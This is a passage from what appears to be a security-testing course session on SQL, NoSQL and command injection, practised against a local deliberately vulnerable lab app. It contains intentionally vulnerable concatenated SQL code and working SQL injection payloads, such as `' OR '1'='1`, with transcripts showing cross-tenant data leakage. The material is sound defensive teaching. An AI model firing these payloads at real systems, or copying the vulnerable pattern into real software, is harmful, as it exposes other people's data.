# Session 5: Server-Side Injection — SQLi, NoSQLi and Command Injection

<div style="display: flex; gap: 12px; flex-wrap: wrap; margin: 1.5rem 0 0.5rem 0;">
  <a href="/pdfs/sessions/security-testing-owasp/session-5-en.pdf" class="download-btn" target="_blank" rel="noopener noreferrer"><svg viewBox="0 0 24 24"><path d="M5 20h14v-2H5v2zm0-10h4V4h6v6h4l-7 7-7-7z"/></svg>View Course Material (PDF)</a>
  <a href="https://github.com/gdatcu/qualiadept-security-testing-owasp" class="download-btn" target="_blank" rel="noopener noreferrer"><svg viewBox="0 0 24 24"><path d="M12 2A10 10 0 0 0 2 12c0 4.42 2.87 8.17 6.84 9.5.5.08.66-.23.66-.5v-1.69c-2.77.6-3.36-1.34-3.36-1.34-.46-1.16-1.11-1.47-1.11-1.47-.91-.62.07-.6.07-.6 1 .07 1.53 1.03 1.53 1.03.87 1.52 2.34 1.07 2.91.83.09-.65.35-1.09.63-1.34-2.22-.25-4.55-1.11-4.55-4.92 0-1.11.38-2 1.03-2.71-.1-.25-.45-1.29.1-2.64 0 0 .84-.27 2.75 1.02.79-.22 1.65-.33 2.5-.33.85 0 1.71.11 2.5.33 1.91-1.29 2.75-1.02 2.75-1.02.55 1.35.2 2.39.1 2.64.65.71 1.03 1.6 1.03 2.71 0 3.82-2.34 4.66-4.57 4.91.36.31.69.92.69 1.85V21c0 .27.16.59.67.5C19.14 20.16 22 16.42 22 12A10 10 0 0 0 12 2z"/></svg>FinPulse Vulnerable/Secure Lab (GitHub)</a>
</div>

In Module 2 you checked **who** is allowed to perform an action: authentication, sessions, JWTs (Session 3) and access control across tenants and roles (Session 4). Module 3 changes the question: we assume the user is who they claim to be and is allowed to use the route, but **what does the application do with the data they send?** A search filter, a sort parameter, a JSON field or the name of an export file are, for the application, simple values. If they end up pasted into an SQL query, a MongoDB query object or a command line, they stop being data and become **instructions**. That, in essence, is injection: one of the oldest vulnerability classes, still present in major incidents, from TalkTalk (2015) to MOVEit Transfer (2023).

For a QA engineer, injection has a rare quality: it can be **tested systematically**. Every input has a context (string, number, column name, operator, command argument), every context has a few safe detection probes, and the difference between a normal response and an "odd" one can be measured and automated. In this session you learn the method, apply it to three real routes of the FinPulse lab and verify the fixes down to the line of code.

**By the end of this session you will be able to:**

- explain the mechanism shared by all injections (data mixed with code in the same channel) and identify the **sources** and **sinks** in an application;
- recognise the **context** in which a value lands in an SQL query (string, number, identifier in `ORDER BY`, keyword, `LIMIT`/`OFFSET`) and choose the right probe;
- detect **SQL Injection** with non-destructive probes: the error on a single quote, the doubled quote, the boolean contrast `AND '1'='1` / `AND '1'='2`, the `CASE WHEN` expression in `ORDER BY`, the wrong type in `LIMIT`;
- prove impact without breaking anything: a row from another tenant is proof, a `DROP TABLE` is never necessary;
- test **NoSQL operator injection** (`{"$ne": null}`, `$regex`, unexpected fields) against a JSON API;
- test **OS command injection** (`;`, `&&`, `|`, `$( )`, time-based detection) on an export service, using the lab's **simulated** shell;
- verify **real fixes**: parameterised queries, allowlists for columns and directions, type validation, no shell (`execFile` with separate arguments), and explain why manual escaping, blocklists and a WAF are not fixes;
- write vulnerability reports with CVSS 4.0 vectors and Playwright regression tests, including a table-driven fuzzer for all parameters of a route.

::: danger ⚖️ Authorised environments only
In this session you send, for the first time in the course, **payloads** deliberately built to change the behaviour of an interpreter. The rules get stricter, not looser:

- All requests go **exclusively** to the local FinPulse lab (`http://localhost:3000` vulnerable, `http://localhost:3001` secure) or to OWASP Juice Shop running locally in Docker.
- You use **detection** probes only: the single quote, the boolean contrast, `CASE WHEN`, the fake `id`/`whoami` commands of the simulated shell. You never write `DROP`, `DELETE`, `UPDATE`, `INSERT`, `SHUTDOWN`, `xp_cmdshell`, `rm`, you never try *reverse shells* and you never exfiltrate data "to see how far it goes".
- Automated tools (sqlmap, the ZAP active scanner) run **only** against the lab, at the lowest risk level and only after you have read their documentation. On a real staging environment they can modify or delete data, even with "safe" settings.
- The shell behind `POST /api/v1/exports` is **simulated** by the lab: it starts no process, does not touch the real file system and has no network access. Its behaviour is realistic so that you can practise, not so that you can attack anything else.
:::

> 💡 Did you know? Injection is **A03 in the OWASP Top 10:2021** (which also absorbed Cross-Site Scripting) and moved down to **A05 in the 2025 edition**, not because it disappeared but because other categories (misconfiguration, the supply chain) grew faster. The blocks marked with the `qa@finpulse-lab:~$` prompt come from the lab's `examples/s5/` scripts. Every output shown is the **real transcript** from GitHub Actions (the `transcripts.yml` workflow, run https://github.com/gdatcu/qualiadept-security-testing-owasp/actions/runs/48085329303, lab v4); response times (`time=…`) differ on every run.

## Chapter 1: The Anatomy of an Injection 💉

::: info 🧠 Perspective
In the Manual Testing course you learned equivalence partitions and boundary values: for a "name" field you test empty, one character, 255 characters, diacritics. In security you add a new partition that functional testing almost always ignores: **the characters that mean something to the interpreter behind the field**. For SQL, the single quote. For the shell, the semicolon. For MongoDB, an object instead of a string. Same discipline, different oracle.
:::

### 1.1 Data and code in the same channel

All injections have the same cause: the application builds a **text** that will be interpreted by someone else (the SQL engine, the shell, the MongoDB query engine, a template engine) and **pastes** into it a value that came from the user. The interpreter has no way of knowing which part of the text the programmer wrote and which part came from the form. If the value contains characters with a special meaning, it changes its role: from **data** it becomes **code**.

![Fig. 1 — The anatomy of an injection: the programmer's template, the user's value, the interpreter](/images/sessions/security-testing-owasp/sec_s5_en/fig01_injection_anatomy.png)
<span class="image-caption">**Fig. 1** — The anatomy of an injection: the programmer's template, the user's value, the interpreter:</span>

- The programmer writes a **template**: `... AND status='` + value + `'`. In their mind, the value will always be `completed`, `pending` or `failed`.
- The user sends `x' OR '1'='1`. The quote **closes** the string opened by the programmer and the rest becomes SQL syntax.
- The interpreter receives a single text and executes all of it: the condition `OR '1'='1'` is always true, so the filter (including the tenant filter) no longer matters.
- At the bottom, the correct variant: the template has a **placeholder** (`?`) and the value travels **separately**. The interpreter compiles the structure first, then binds the value as data, whatever it contains.
- **The takeaway:** injection is not a problem of "dangerous characters" but of **separation**. The real fix separates structure from data; filtering characters only hides the problem.

### 1.2 Sources and sinks

To test systematically you think in terms of **sources** (where user-controlled data comes in) and **sinks** (the places where the data is interpreted). The map from Session 1 gives you the sources; the code and the documentation give you the sinks.

![Fig. 2 — User-controlled data sources and the sinks where they can become code](/images/sessions/security-testing-owasp/sec_s5_en/fig02_sources_sinks.png)
<span class="image-caption">**Fig. 2** — User-controlled data sources and the sinks where they can become code:</span>

- **Direct sources:** query string parameters, the JSON or form body, headers (`User-Agent`, `X-Forwarded-For`, `Referer`), cookies, the names and content of uploaded files, path segments (`/reports/:id`).
- **Indirect sources:** data saved earlier (a customer name, a comment) and read back later by another process. This is where **second-order** injection appears: the value is stored correctly but used unsafely in a nightly export.
- **Sinks:** the SQL engine, the NoSQL engine, the operating system shell, LDAP, XPath, template engines (SSTI), HTTP headers (CRLF), log files, the interpreter of an AI model (prompt injection).
- One source can reach several sinks: the same `filename` field can go into a conversion command **and** into a file path (path traversal, Session 6).
- **The takeaway:** for every row of the Attack Surface Matrix (Session 1) you add a new column: "which sink does the value reach?". The rows where the answer is "SQL", "shell" or "NoSQL query" go into this session's test plan.

![Photo 1 — Syringes of different volumes, with hypodermic needles](/images/sessions/security-testing-owasp/photos/sec_s5_syringe.jpg)
<span class="image-caption">**Photo 1** — Syringes of different volumes, with hypodermic needles. The vulnerability's name comes from the same image: a foreign substance introduced directly into a system that treats it as its own. Source: Intropin, Wikimedia Commons, licence CC BY-SA 3.0 (https://commons.wikimedia.org/wiki/File:Syringe_with_needle_(2).JPG).</span>

### 1.3 The injection family in the classifications you use

| Classification | SQL Injection | NoSQL Injection | OS Command Injection |
|---|---|---|---|
| OWASP Top 10:2021 | A03 Injection | A03 Injection | A03 Injection |
| OWASP Top 10:2025 | **A05** Injection | **A05** Injection | **A05** Injection |
| OWASP API Security Top 10 | was **API8:2019 Injection**; the 2023 edition no longer has a separate category (you find it under API10:2023 Unsafe Consumption of APIs, when the data comes from a third-party API) | same | same |
| CWE | CWE-89 | CWE-943 (Improper Neutralization of Special Elements in Data Query Logic) | CWE-78; CWE-88 for *argument injection* |
| OWASP WSTG | WSTG-INPV-05 (Testing for SQL Injection) | WSTG-INPV-05 (NoSQL section) | WSTG-INPV-12 (Testing for Command Injection) |
| OWASP ASVS 5.0 | V1 Encoding and Sanitization (parameterised queries), V2 Validation and Business Logic | V1, V2 | V1 (no shell, separate arguments), V2 |

![Fig. 3 — Traceability of an injection: from the OWASP category to the test in the suite](/images/sessions/security-testing-owasp/sec_s5_en/fig03_traceability.png)
<span class="image-caption">**Fig. 3** — Traceability of an injection: from the OWASP category to the test in the suite:</span>

- On the left, the **category** (A03:2021 / A05:2025), which management recognises and which appears in audit reports.
- In the middle, the **weakness** (CWE-89, CWE-943, CWE-78), which developers and static analysis tools (SAST) recognise.
- Then the **test procedure** (WSTG-INPV-05, WSTG-INPV-12) and the **verifiable requirement** (ASVS V1/V2) that you use in the test plan.
- On the right, **your artefacts**: reports FP-SEC-501…503 and the tests `injection.spec.ts` and `mission-injection-fuzz.spec.ts`.
- **The takeaway:** a well-classified finding can be traced in both directions: from an audit requirement down to the test that proves it, and back.

> 💡 Did you know? The OWASP Top 10:2021 moved **Cross-Site Scripting** into the Injection category (A03), because the mechanism is the same: data interpreted as code, this time by the browser. In the course we treat XSS separately, in Session 6, because it is tested differently (HTML context, DOM, CSP), but in reports you still classify it as A03:2021 / A05:2025, with CWE-79.

### 1.4 Why injection still exists in 2026

Parameterised queries have existed for more than 25 years and every modern framework offers them by default. Yet injection keeps appearing in major incidents. The causes you will recognise in real projects:

- **Contexts that cannot be parameterised:** column names and the sort direction (`ORDER BY`), table names, the list of fields. The programmer discovers that `?` does not work there and goes back to concatenation.
- **"Raw" ORM queries:** `sequelize.query()`, `knex.raw()`, `$queryRawUnsafe()` in Prisma, `.raw()`/`.extra()` in Django, HQL built with `+` in Hibernate. The ORM only protects its standard API.
- **Legacy code:** old pages, inherited with an acquisition, that nobody knows any more (exactly the TalkTalk case, in the Bonus).
- **Unexpected types:** a JSON API that receives an object where it expected a string (NoSQL injection), a repeated parameter that becomes an array.
- **The "convenient" shell:** `exec("convert " + filename)` is shorter than `execFile("convert", [filename])`.
- **Filters instead of separation:** a `replace("'", "")` that "fixes" the reported bug and leaves the numeric contexts open.

::: info 🧪 Reflection exercise
Pick an application you work on (or FinPulse) and list five inputs that are **not** visible form fields: a sort parameter, a header, a file name, a value stored and read back, a nested JSON field. For each, write which sink you think it reaches and how you could find out for sure (the API documentation, a question to the developer, an error message, the staging logs). Keep the list: you will turn it into a test plan in Chapter 8.
:::

## Chapter 2: SQL from the Tester's Point of View 🗄️

::: info 🧠 Perspective
You do not need to be a database administrator to test SQL Injection, but you do need to be able to read a query and picture what it looks like on the server when you send a parameter. In the Python course you wrote queries with `sqlite3` and `?` placeholders; now you look at the same query from the other side: what happens if someone did **not** use placeholders.
:::

### 2.1 The query behind the transaction list

The FinPulse "Transactions" screen has search, a status filter, sorting and pagination. The request looks like this:

```http
GET /api/v1/transactions?search=Stripe&status=completed&sort=amount&order=asc&page=1&limit=10 HTTP/1.1
Host: localhost:3000
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9…
```

In vulnerable mode the server builds the query by concatenation. The code is exactly the one in `lab/src/routes/api.js`:

```javascript
// VULNERABLE: every parameter is concatenated into the SQL text
let where = `WHERE tenantId='${tenant}' AND description LIKE '%${search}%'`;
if (status !== '') where += ` AND status='${status}'`;
const offset = (Number(page) - 1) * Number(limit);
const sql = `SELECT ${TX_COLUMNS} FROM transactions ${where} ORDER BY ${sort} ${order} LIMIT ${limit} OFFSET ${Number.isNaN(offset) ? page : offset}`;
```

With the parameters of the request above, the SQLite engine receives the text:

```sql
SELECT id, tenantId, createdAt, description, counterparty, amount, currency, status
FROM transactions
WHERE tenantId='t-alpha' AND description LIKE '%Stripe%' AND status='completed'
ORDER BY amount asc LIMIT 10 OFFSET 0
```

The value `t-alpha` comes from the verified token, not from the request, but it too is pasted into the text. All other six values come straight from the client.

### 2.2 Five contexts, five different probes

![Fig. 4 — The contexts in which parameters land in an SQL query](/images/sessions/security-testing-owasp/sec_s5_en/fig04_sql_contexts.png)
<span class="image-caption">**Fig. 4** — The contexts in which parameters land in an SQL query:</span>

- **String literal** (`search`, `status`): the value sits between quotes. The classic probe is the single quote: it closes the string and breaks the syntax.
- **Identifier** (`sort`): the value is a column name, without quotes. A quote is no longer needed: any valid SQL expression is accepted (`CASE WHEN … END`, `(SELECT …)`). Placeholders **cannot** be used here.
- **Keyword** (`order`): `asc`/`desc`. Any extra text continues the query.
- **Number** (`limit`, `page` → `OFFSET`): no quotes; the probes are the wrong type (`abc`) and arithmetic expressions (`5-1`).
- **The value from the token** (`tenantId`): not directly controlled by the client, but if the token could be forged (Session 3), it would become a source too.
- **The takeaway:** "I tested SQLi with a quote in the search field" does not mean the route is safe. Every context needs its own probe, and the `ORDER BY` and `LIMIT` contexts are the most often forgotten, by testers and developers alike.

### 2.3 The types of SQL Injection and what we use

![Fig. 5 — The types of SQL Injection, from the visible ones to the blind ones](/images/sessions/security-testing-owasp/sec_s5_en/fig05_sqli_taxonomy.png)
<span class="image-caption">**Fig. 5** — The types of SQL Injection, from the visible ones to the blind ones:</span>

- **In-band, error-based:** the database error message reaches the client (`SQLITE_ERROR: unrecognized token…`). The easiest to detect. Vulnerable FinPulse is exactly like this.
- **In-band, UNION-based:** the attacker appends `UNION SELECT` to paste the results of another query into the response. We do **not** use it: it is an exfiltration technique, not a detection one.
- **Inferential (blind), boolean:** the response contains no errors, but it changes depending on whether an injected condition is true or false (`AND '1'='1` versus `AND '1'='2`). It is our main **confirmation** technique.
- **Inferential (blind), time-based:** the response is identical, but a delay function (`pg_sleep`, `WAITFOR DELAY`, `SLEEP`) proves execution. We only mention it in theory: on shared environments it can block database connections.
- **Out-of-band:** the database is made to contact an external server (DNS, HTTP). Completely excluded from the course.
- **Second order:** the payload is stored cleanly and executed later, by other code. It is tested by following the stored data to every place where it is reused.
- **The takeaway:** as a QA tester you need only the first two safe techniques (the error and the boolean contrast) to prove the vulnerability. Leave the rest to an authorised penetration test with written rules of engagement.

### 2.4 The seven-step detection method

![Fig. 6 — The QualiAdept injection detection method, in seven steps](/images/sessions/security-testing-owasp/sec_s5_en/fig06_detection_workflow.png)
<span class="image-caption">**Fig. 6** — The QualiAdept injection detection method, in seven steps:</span>

- **(1) Inventory:** every input of the route (including the "invisible" ones: `sort`, `order`, `page`, `limit`, headers).
- **(2) Baseline:** the legitimate request, with its response saved (status, number of results, order). Without a baseline you cannot compare anything.
- **(3) Syntax probe:** a character with a special meaning for that context (`'`, `"`, `)`, `abc` for numbers). You look for `500`s, database messages, different responses.
- **(4) Contrast:** two variants that should give the same result if the input is treated as data, but different results if it is treated as code (`''` versus `'`, `AND '1'='1` versus `AND '1'='2`, `CASE WHEN 1=1` versus `CASE WHEN 1=2`).
- **(5) Minimal proof of impact:** a result that a correct query could never return (a row of another tenant). You **stop** here.
- **(6) Report:** the exact request, the response, the impact, the CVSS vector, the proposed fix.
- **(7) Retest + regression:** the same sequence against the fixed version, then the automated test in the suite.
- **The takeaway:** every step produces saved evidence. A report that jumps from step 3 to "it could delete the database" will not be taken seriously; one that shows step 5 cannot be disputed.

::: tip 💡 QualiAdept Analogy
Think of a dictation. The teacher (the application) dictates a sentence and the pupil (the interpreter) writes down exactly what they hear. If the teacher also reads aloud the text a parent wrote on a note ("…and then the pupil goes home early"), the pupil has no way of knowing that this part is not part of the lesson. A parameterised query means the parent's note is put in a sealed envelope labelled "text to copy only", instead of being read as a continuation of the lesson.
:::

### 2.5 A quote is not an attack, but it is a question

Many testers avoid the single quote for fear they "will break something". On an authorised environment, a quote in the search field is a perfectly legitimate question: *"do you treat this value as text?"*. Real names contain quotes (`O'Brien`, `D'Angelo`, `L'Oréal`), so the application **must** accept them. A `500` on `O'Brien` is, first of all, a functional bug that affects real customers.

::: warning 🕵️ Tester's Eye: Differences matter more than errors
Don't stop at the question "do I get an error?". For each probe note: the **status code**, the **number of results**, their **order**, the **response time** and the body **length**. An application that hides errors correctly (answers `200` with an empty list to any problem) can be just as vulnerable; you only see it by comparing `AND '1'='1` (normal results) with `AND '1'='2` (zero results). In Postman you can save these values in variables and compare them with a simple test in the *Post-response* tab; in Playwright you compare them directly in assertions (Chapter 8).
:::

## Chapter 3: Lab — SQL Injection in the Transaction List 🧪

::: info 🧠 Perspective
You apply the method from Chapter 2 to the `GET /api/v1/transactions` route, with the `tenantA_user` account (Alice, Org Alpha). Org Alpha has 20 transactions in the seed (ids 9001–9020), Org Beta has 10 (9021–9030). Any id above 9020 that appears in Alice's response is a cross-tenant data leak, exactly the kind of impact you documented in Session 4 for BOLA, this time obtained through a different mechanism.
:::

### 3.1 Baseline: what the route returns when everything is legitimate

Before any probe you save the normal behaviour: a search for "Stripe" with status `completed`, sorted ascending by amount, and a second page with five results. The seed descriptions are partly in Romanian: "Încasare Stripe Payments Europe" [Stripe Payments Europe receipt].

::: info 🧪 FinPulse Lab: the baseline of the transactions route
```console
qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ curl -s \
  "http://localhost:3000/api/v1/transactions?search=Stripe&status=completed&sort=amount&order=asc" \
  -H "Authorization: Bearer $TOKEN" | jq \
  '{total, page, limit, items: [.items[] | {id, description, amount, status}]}'
{
  "total": 2,
  "page": 1,
  "limit": 10,
  "items": [
    {
      "id": 9001,
      "description": "Încasare Stripe Payments Europe",
      "amount": 10,
      "status": "completed"
    },
    {
      "id": 9011,
      "description": "Încasare Stripe Payments Europe",
      "amount": 4200.7,
      "status": "completed"
    }
  ]
}

qa@finpulse-lab:~$ curl -s \
  "http://localhost:3000/api/v1/transactions?sort=id&order=asc&page=2&limit=5" -H \
  "Authorization: Bearer $TOKEN" | jq -c \
  '{page, limit, total, ids: [.items[].id]}'
{"page":2,"limit":5,"total":20,"ids":[9006,9007,9008,9009,9010]}
```

- The response has the shape `{"items":[…],"page":1,"limit":10,"total":N}`. For "Stripe" + `completed` there are two transactions (9001 with 10 EUR and 9011 with 4,200.70 EUR), sorted ascending.
- Pagination works: page two with `limit=5`, sorted by `id`, contains 9006–9010, and `total` stays 20 (all Org Alpha transactions).
- In secure mode the responses are **identical**. That is the first thing you check after a fix: legitimate functionality must remain unchanged (section 4.6).
:::

### 3.2 The syntax probe: the single quote and the doubled quote

We send a single quote, first in `search` (context `LIKE '%…%'`), then in `status` (context `='…'`), and each time the variant with **two** quotes. The variable `F` is a `jq` filter that prints, briefly, either the error or the number of results, the tenants and the ids, so each response fits in a few lines.

::: info 🧪 FinPulse Lab: the single quote in vulnerable mode
```console
qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ F='if .error then {error, message} + (if .sql then {sql} else {} end) else {total, tenants: ([.items[].tenantId] | unique | join(" ")), ids: ([.items[].id] | map(tostring) | join(" "))} end'

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3000/api/v1/transactions" --data-urlencode "search='" -H \
  "Authorization: Bearer $TOKEN"
HTTP 500

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "error": "internal_error",
  "message": "SQLITE_ERROR: unrecognized token: \"'\"",
  "sql": "SELECT id, tenantId, createdAt, description, counterparty, amount, currency, s
tatus FROM transactions WHERE tenantId='t-alpha' AND description LIKE '%'%' ORDER BY cre
atedAt desc LIMIT 10 OFFSET 0"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3000/api/v1/transactions" --data-urlencode "search=''" -H \
  "Authorization: Bearer $TOKEN"
HTTP 200

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "total": 0,
  "tenants": "",
  "ids": ""
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3000/api/v1/transactions" --data-urlencode "status=completed'" \
  -H "Authorization: Bearer $TOKEN"
HTTP 500

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "error": "internal_error",
  "message": "SQLITE_ERROR: unrecognized token: \"'completed''\"",
  "sql": "SELECT id, tenantId, createdAt, description, counterparty, amount, currency, s
tatus FROM transactions WHERE tenantId='t-alpha' AND description LIKE '%%' AND status='c
ompleted'' ORDER BY createdAt desc LIMIT 10 OFFSET 0"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3000/api/v1/transactions" --data-urlencode \
  "status=completed''" -H "Authorization: Bearer $TOKEN"
HTTP 200

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "total": 0,
  "tenants": "",
  "ids": ""
}
```

- **One quote** produces a `500` and the engine's raw message: `SQLITE_ERROR: unrecognized token: "'"`. The response even contains the **complete query** (the `sql` field), with the table name and all column names: a separate information leak (CWE-209), which you learned to recognise in Session 2.
- **Two quotes** give `200` and zero results. In SQL, `''` inside a string means "a literal quote", so the syntax becomes valid again. The pair `'` → error / `''` → OK is the classic signature: your input is part of the SQL syntax.
- In `status`, the same pair: `completed'` → `500`, `completed''` → `200` with zero results (no transaction has the status `completed'`).

The same requests in secure mode:

```console
qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ F='if .error then {error, message} + (if .sql then {sql} else {} end) else {total, tenants: ([.items[].tenantId] | unique | join(" ")), ids: ([.items[].id] | map(tostring) | join(" "))} end'

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3001/api/v1/transactions" --data-urlencode "search='" -H \
  "Authorization: Bearer $TOKEN"
HTTP 200

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "total": 0,
  "tenants": "",
  "ids": ""
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3001/api/v1/transactions" --data-urlencode "search=''" -H \
  "Authorization: Bearer $TOKEN"
HTTP 200

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "total": 0,
  "tenants": "",
  "ids": ""
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3001/api/v1/transactions" --data-urlencode "status=completed'" \
  -H "Authorization: Bearer $TOKEN"
HTTP 400

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "error": "bad_request",
  "message": "Invalid status"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3001/api/v1/transactions" --data-urlencode \
  "status=completed''" -H "Authorization: Bearer $TOKEN"
HTTP 400

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "error": "bad_request",
  "message": "Invalid status"
}
```

- In `search`, the quote is treated as **data**: the parameterised query looks for descriptions containing a quote and finds none (`200`, zero results). No error, no internal message.
- In `status`, the value must be one of `completed`, `pending`, `failed`. Anything else receives `400 Invalid status` before it reaches the database.
:::

### 3.3 The boolean contrast and the cross-tenant proof

The error shows that the quote reaches SQL. The boolean contrast shows that the **logic** of the query can be controlled: we append to `status` a condition that is always true, then one that is always false, and compare with the baseline.

::: info 🧪 FinPulse Lab: the boolean contrast, vulnerable vs. secure
```console
qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ F='if .error then {error, message} + (if .sql then {sql} else {} end) else {total, tenants: ([.items[].tenantId] | unique | join(" ")), ids: ([.items[].id] | map(tostring) | join(" "))} end'

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3000/api/v1/transactions" --data-urlencode "status=completed" \
  -H "Authorization: Bearer $TOKEN"
HTTP 200

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "total": 12,
  "tenants": "t-alpha",
  "ids": "9019 9017 9016 9014 9012 9011 9009 9007 9006 9004"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3000/api/v1/transactions" --data-urlencode \
  "status=completed' AND '1'='1" -H "Authorization: Bearer $TOKEN"
HTTP 200

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "total": 12,
  "tenants": "t-alpha",
  "ids": "9019 9017 9016 9014 9012 9011 9009 9007 9006 9004"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3000/api/v1/transactions" --data-urlencode \
  "status=completed' AND '1'='2" -H "Authorization: Bearer $TOKEN"
HTTP 200

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "total": 0,
  "tenants": "",
  "ids": ""
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3000/api/v1/transactions" --data-urlencode \
  "status=x' OR '1'='1" --data-urlencode "limit=100" -H \
  "Authorization: Bearer $TOKEN"
HTTP 200

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "total": 30,
  "tenants": "t-alpha t-beta",
  "ids": "9020 9030 9019 9018 9017 9029 9016 9015 9028 9014 9027 9013 9012 9026 9011 901
0 9009 9025 9008 9007 9024 9006 9005 9023 9004 9022 9003 9002 9021 9001"
}
```

- `status=completed` (baseline): 12 transactions, all `t-alpha`.
- `status=completed' AND '1'='1`: **still 12**. If the input had been treated as text, no transaction would have had this odd status; the fact that the result is identical to the baseline shows that `AND '1'='1'` was **evaluated** as an SQL condition.
- `status=completed' AND '1'='2`: **zero** results. The false condition cancels everything. The 12/0 contrast between two values that, as text, should both have given zero is the proof of a boolean injection, even in an application that would display no errors.
- `status=x' OR '1'='1` with `limit=100`: **30** results, from **both** tenants (`t-alpha t-beta`), including Org Beta's 9021–9030. This is the proof of impact: Alice reads another company's transactions.

The same requests in secure mode:

```console
qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ F='if .error then {error, message} + (if .sql then {sql} else {} end) else {total, tenants: ([.items[].tenantId] | unique | join(" ")), ids: ([.items[].id] | map(tostring) | join(" "))} end'

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3001/api/v1/transactions" --data-urlencode "status=completed" \
  -H "Authorization: Bearer $TOKEN"
HTTP 200

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "total": 12,
  "tenants": "t-alpha",
  "ids": "9019 9017 9016 9014 9012 9011 9009 9007 9006 9004"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3001/api/v1/transactions" --data-urlencode \
  "status=completed' AND '1'='1" -H "Authorization: Bearer $TOKEN"
HTTP 400

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "error": "bad_request",
  "message": "Invalid status"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3001/api/v1/transactions" --data-urlencode \
  "status=completed' AND '1'='2" -H "Authorization: Bearer $TOKEN"
HTTP 400

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "error": "bad_request",
  "message": "Invalid status"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3001/api/v1/transactions" --data-urlencode \
  "status=x' OR '1'='1" --data-urlencode "limit=100" -H \
  "Authorization: Bearer $TOKEN"
HTTP 400

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "error": "bad_request",
  "message": "Invalid status"
}
```

- The baseline is identical (12 transactions). Every injected variant receives `400 Invalid status`: enum validation stops the value at the door, and the parameterised query would have treated it as text anyway.
:::

### 3.4 Why `OR '1'='1` also cancels the tenant filter

![Fig. 7 — Operator precedence: why OR "jumps over" the tenant filter](/images/sessions/security-testing-owasp/sec_s5_en/fig07_precedence.png)
<span class="image-caption">**Fig. 7** — Operator precedence: why OR "jumps over" the tenant filter:</span>

- The resulting query is `WHERE tenantId='t-alpha' AND description LIKE '%%' AND status='x' OR '1'='1'`.
- In SQL, `AND` takes precedence over `OR`. The expression is therefore read as `(tenantId='t-alpha' AND … AND status='x') OR ('1'='1')`.
- The right-hand side is always true, so **every row** in the table passes the filter, regardless of tenant.
- The same cause makes `COUNT(*)` return 30: the application uses the same `WHERE` for the total.
- **The takeaway:** a tenant filter placed in the **same** query as an injectable parameter protects nothing. Tenant isolation must withstand an injection too (for example through *Row-Level Security* in PostgreSQL or separate database accounts), not just "well-behaved" requests.

### 3.5 The contexts without quotes: `ORDER BY` and `LIMIT`

In `sort` the value is an **identifier**. You do not need to close any string: any valid expression goes straight into `ORDER BY`. The safe probe is a `CASE WHEN` expression that sorts by `amount` if a condition is true and by `id` if it is false. If the **order** of the results changes with the condition, you control the query, without extracting a single bit of data.

::: info 🧪 FinPulse Lab: ORDER BY and LIMIT, vulnerable vs. secure
```console
qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ F='if .error then {error, message} + (if .sql then {sql} else {} end) else {total, tenants: ([.items[].tenantId] | unique | join(" ")), ids: ([.items[].id] | map(tostring) | join(" "))} end'

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3000/api/v1/transactions" --data-urlencode "sort=amount" \
